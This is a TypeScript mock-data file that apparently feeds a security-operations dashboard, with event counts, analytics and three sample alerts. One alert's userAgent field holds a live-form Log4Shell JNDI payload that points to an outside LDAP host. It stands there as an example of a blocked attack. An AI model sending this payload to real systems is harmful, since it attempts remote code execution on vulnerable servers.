import type { LiveMonitoringData } from "../types";

export const mockLiveData: LiveMonitoringData = {
  topSummary: {
    eventsToday: "1,245,890",
    eventsPerMinute: "450",
    criticalEvents: "12",
    streamStatus: "Active",
    lastUpdated: new Date().toISOString(),
  },
  metrics: [
    { label: "Incoming Events", value: "450/s", trend: "+12%", isPositive: false },
    { label: "Processed Events", value: "448/s", trend: "Stable", isPositive: true },
    { label: "Critical Alerts", value: "12", trend: "+3", isPositive: false, isCritical: true },
    { label: "Blocked Requests", value: "14,502", trend: "+5%", isPositive: true },
    { label: "Failed Logins", value: "89", trend: "-12", isPositive: true },
    { label: "Web Attacks", value: "45", trend: "+2", isPositive: false },
    { label: "Suspicious Traffic", value: "124 GB", trend: "Stable", isPositive: false },
    { label: "Active Sources", value: "8,902", trend: "+140", isPositive: false }
  ],
  events: [
    {
      id: "EVT-89410",
      timestamp: new Date(Date.now() - 1000 * 30).toISOString(),
      severity: "Critical",
      eventType: "Exploit Attempt",
      sourceIp: "185.199.108.153",
      destination: "API Gateway",
      rule: "WAF: Log4Shell Pattern Detected",
      mitreTechnique: "T1190",
      status: "Blocked",
      analyst: "Auto",
      networkDetails: {
        protocol: "TCP",
        sourcePort: 44923,
        destinationPort: 443,
        bytesSent: 1024,
        bytesReceived: 0
      },
      httpRequest: {
        method: "GET",
        url: "/api/v1/authenticate",
        userAgent: "${jndi:ldap://185.199.108.153:1389/Exploit}",
        statusCode: 403
      },
      relatedIncidents: ["INC-9021"],
      threatIntel: {
        indicator: "185.199.108.153",
        confidence: "High",
        campaign: "Log4J Mass Scanning"
      },
      analystNotes: "Automated block applied by WAF. Known scanning IP from Threat Intel feed.",
      recommendedActions: ["Verify WAF rules are applied to all endpoints", "Check for successful requests prior to block"],
      timeline: [
        { time: new Date(Date.now() - 1000 * 30).toISOString(), action: "Event Created", actor: "System" },
        { time: new Date(Date.now() - 1000 * 29).toISOString(), action: "Alert Generated", actor: "WAF" },
        { time: new Date(Date.now() - 1000 * 28).toISOString(), action: "Processed and Blocked", actor: "Auto-Response" }
      ]
    },
    {
      id: "EVT-89409",
      timestamp: new Date(Date.now() - 1000 * 120).toISOString(),
      severity: "High",
      eventType: "Anomalous Login",
      sourceIp: "45.79.18.23",
      destination: "VPN Gateway",
      rule: "Identity: Impossible Travel",
      mitreTechnique: "T1078",
      status: "Investigating",
      analyst: "J. Doe",
      networkDetails: {
        protocol: "UDP",
        sourcePort: 51820,
        destinationPort: 51820,
        bytesSent: 4502,
        bytesReceived: 1205
      },
      relatedIncidents: [],
      threatIntel: {
        indicator: "45.79.18.23",
        confidence: "Medium",
        campaign: "Unknown"
      },
      analystNotes: "User logged in from NY and London within 2 hours. Investigating session tokens.",
      recommendedActions: ["Force MFA Re-authentication", "Disable user account temporarily", "Check VPN logs for lateral movement"],
      timeline: [
        { time: new Date(Date.now() - 1000 * 120).toISOString(), action: "Event Created", actor: "System" },
        { time: new Date(Date.now() - 1000 * 115).toISOString(), action: "Detected", actor: "Identity Provider" },
        { time: new Date(Date.now() - 1000 * 60).toISOString(), action: "Investigation Started", actor: "J. Doe" }
      ]
    },
    {
      id: "EVT-89408",
      timestamp: new Date(Date.now() - 1000 * 240).toISOString(),
      severity: "Medium",
      eventType: "Suspicious Process",
      sourceIp: "10.0.5.42",
      destination: "Localhost",
      rule: "EDR: PowerShell Encoded Command",
      mitreTechnique: "T1059",
      status: "Alerted",
      analyst: "Unassigned",
      networkDetails: {
        protocol: "N/A",
        sourcePort: 0,
        destinationPort: 0,
        bytesSent: 0,
        bytesReceived: 0
      },
      relatedIncidents: ["INC-9018"],
      threatIntel: {
        indicator: "powershell.exe -enc",
        confidence: "Low",
        campaign: "Internal Threat"
      },
      analystNotes: "Requires review. Could be IT admin script.",
      recommendedActions: ["Decode PowerShell payload", "Check parent process"],
      timeline: [
        { time: new Date(Date.now() - 1000 * 240).toISOString(), action: "Event Created", actor: "System" },
        { time: new Date(Date.now() - 1000 * 235).toISOString(), action: "Alert Generated", actor: "EDR" }
      ]
    }
  ],
  analytics: {
    eventsOverTime: [
      { time: "10:00", count: 1200 },
      { time: "10:05", count: 1450 },
      { time: "10:10", count: 1300 },
      { time: "10:15", count: 2100 },
      { time: "10:20", count: 1800 },
      { time: "10:25", count: 1550 }
    ],
    severityDistribution: [
      { name: "Critical", value: 12 },
      { name: "High", value: 145 },
      { name: "Medium", value: 890 },
      { name: "Low", value: 3450 }
    ],
    attackTypes: [
      { name: "Web Exploits", value: 45 },
      { name: "Malware", value: 25 },
      { name: "Phishing", value: 35 },
      { name: "Brute Force", value: 55 }
    ],
    mitreDistribution: [
      { name: "Initial Access", value: 120 },
      { name: "Execution", value: 85 },
      { name: "Persistence", value: 45 },
      { name: "Defense Evasion", value: 65 }
    ],
    sourceCountries: [
      { name: "United States", value: 450 },
      { name: "Russia", value: 320 },
      { name: "China", value: 280 },
      { name: "Brazil", value: 150 },
      { name: "Unknown", value: 85 }
    ],
    topRules: [
      { name: "WAF: SQL Injection", count: 450 },
      { name: "EDR: Suspicious PowerShell", count: 320 },
      { name: "Identity: Impossible Travel", count: 180 },
      { name: "Network: Port Scan", count: 150 }
    ]
  },
  sidebar: {
    threatLevel: "Elevated",
    mostActiveSource: { ip: "185.199.108.153", count: 12450, country: "Russia" },
    latestCritical: { message: "Log4Shell Exploit Attempt on API Gateway", time: "30s ago" },
    recentlyTriggeredRules: [
      { rule: "WAF: Log4Shell Pattern", time: "30s ago" },
      { rule: "Identity: Impossible Travel", time: "2m ago" },
      { rule: "EDR: Encoded PowerShell", time: "4m ago" }
    ],
    analystActivity: [
      { name: "J. Doe", action: "Started investigating EVT-89409", time: "1m ago" },
      { name: "System", action: "Auto-blocked EVT-89410", time: "30s ago" },
      { name: "A. Smith", action: "Closed INC-9015", time: "15m ago" }
    ]
  }
};
